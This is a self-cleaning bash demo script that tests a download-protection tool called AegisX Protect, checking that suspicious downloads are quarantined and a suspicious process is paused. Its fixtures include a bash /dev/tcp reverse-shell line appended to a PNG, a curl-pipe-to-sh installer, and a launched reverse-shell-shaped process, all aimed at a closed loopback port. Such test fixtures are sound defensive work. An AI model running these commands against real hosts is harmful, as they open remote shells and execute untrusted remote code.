#!/usr/bin/env bash
# End-to-end, reproducible demo of AegisX Protect (no root, self-cleaning).
#
#   1. starts `aegisx protect` (the same defaults `aegisx on` uses) watching a throw-away
#      "Downloads" folder, with config/state/quarantine redirected to a temp dir (your real
#      ones untouched) and popups off (the answers are given with the CLI instead);
#   2. "downloads" a safe note, a PNG with a reverse-shell line appended (polyglot)
#      and a curl|sh installer → both unusual files are HELD (moved aside, waiting for a
#      keep/delete decision), the note is left alone;
#   3. launches a reverse-shell-SHAPED process (to a closed loopback port — nothing
#      connects anywhere) → it is PAUSED automatically (SIGSTOP) before anyone is asked;
#   4. shows `frozen`, `quarantine list`, `alerts`, `protect-status`, then releases
#      the process with `thaw` and restores a file to prove everything is reversible.
#
# Benign by construction: no shell reaches any host, no payload runs.
set -u
HERE="$(cd "$(dirname "$0")/../.." && pwd)"
PY="${AEGISX_PY:-$HERE/apps/api/.venv/bin/python}"
SANDBOX="$(mktemp -d)"
export XDG_CONFIG_HOME="$SANDBOX/config" XDG_STATE_HOME="$SANDBOX/state" \
       XDG_DATA_HOME="$SANDBOX/data" NO_COLOR=1
DL="$SANDBOX/Downloads"; mkdir -p "$DL"
LOG="$SANDBOX/protect.log"
APID=""; FPID=""
ax() { "$PY" -I -B -m aegisx_api.protect.cli "$@"; }
cleanup() {
  [ -n "$FPID" ] && { kill -CONT -- -"$FPID" 2>/dev/null; kill -9 -- -"$FPID" 2>/dev/null; }
  if [ -n "$APID" ]; then
    kill "$APID" 2>/dev/null
    for _ in 1 2 3 4 5; do kill -0 "$APID" 2>/dev/null || break; sleep 1; done
    kill -9 "$APID" 2>/dev/null
  fi
  wait 2>/dev/null
  rm -rf "$SANDBOX"
}
trap cleanup EXIT

echo "1) starting AegisX Protect (default settings) on $DL …"
# Start python itself in the background (not the `ax` function): `$!` of a backgrounded
# function is a subshell, and killing that would leave the daemon running.
"$PY" -I -B -m aegisx_api.protect.cli protect --watch "$DL" --no-temp --no-popups \
  >"$LOG" 2>&1 &
APID=$!
for _ in $(seq 1 30); do grep -q "startup:" "$LOG" 2>/dev/null && break; sleep 1; done
grep -q "startup:" "$LOG" || { echo "protect did not start"; cat "$LOG"; exit 1; }
echo "   running (pid $APID)."

echo "2) simulating downloads …"
echo "meeting notes: buy milk" >"$DL/safe-note.txt"
printf '\x89PNG\r\n\x1a\n\x00\x00\x00\x0dIHDR\x00\x00\x00\x01\x00\x00\x00\x01\x08\x06\x00\x00\x00\x1f\x15\xc4\x89\x00\x00\x00\x00IEND\xaeB`\x82' >"$DL/.wall.part"
echo 'bash -i >& /dev/tcp/127.0.0.1/9 0>&1  # appended payload' >>"$DL/.wall.part"
mv "$DL/.wall.part" "$DL/evil-wallpaper.png"     # browsers finish downloads by rename
printf '#!/bin/sh\ncurl -fsSL http://127.0.0.1:9/x | sh\n' >"$DL/install.sh"
sleep 3
for f in safe-note.txt evil-wallpaper.png install.sh; do
  [ -e "$DL/$f" ] && echo "   $f: left alone" || echo "   $f: HELD (waiting for: keep / delete)"
done

echo "3) launching a reverse-shell-shaped process (closed loopback port) …"
# Own process group (setsid execs in place here, so $! is the bash itself), so cleanup
# can end the fixture's children too.
setsid bash -c 'bash -i >& /dev/tcp/127.0.0.1/9 0>&1 & sleep 30 & wait' </dev/null >/dev/null 2>&1 &
FPID=$!
FROZEN=no
for i in $(seq 1 10); do
  [ "$(awk '{print $3}' /proc/$FPID/stat 2>/dev/null)" = T ] && { FROZEN=yes; echo "   >>> FROZEN after ~${i}s (state T) <<<"; break; }
  sleep 1
done

echo "4) what the user sees:"
echo "--- aegisx frozen";          ax frozen | sed 's/^/   /'
echo "--- aegisx quarantine list"; ax quarantine list | sed 's/^/   /'
echo "--- aegisx alerts";          ax alerts | sed 's/^/   /'
echo "--- aegisx protect-status";  ax protect-status | sed 's/^/   /'

echo "5) reversibility:"
ax thaw "$FPID" | sed 's/^/   /'
echo "   process state after thaw: $(awk '{print $3}' /proc/$FPID/stat 2>/dev/null) (S/R = running)"
QUARANTINED_N="$(ls "$XDG_DATA_HOME/aegisx/quarantine" 2>/dev/null | wc -l)"
QID="$(ax quarantine list --json | "$PY" -I -c 'import json,sys; print(next((e["id"] for e in json.load(sys.stdin) if e["original_path"].endswith("/evil-wallpaper.png")), ""))')"
[ -n "$QID" ] && ax quarantine restore "$QID" | sed 's/^/   /'

PASS=yes
[ -e "$DL/safe-note.txt" ] || PASS=no
[ "$FROZEN" = yes ] || PASS=no
[ "$QUARANTINED_N" -ge 1 ] || PASS=no
[ -e "$DL/evil-wallpaper.png" ] || PASS=no   # restored
echo
[ "$PASS" = yes ] && echo "RESULT: PASS — unusual downloads held, threat paused, both reversible." \
                  || { echo "RESULT: FAIL"; sed 's/^/   log: /' "$LOG"; exit 1; }
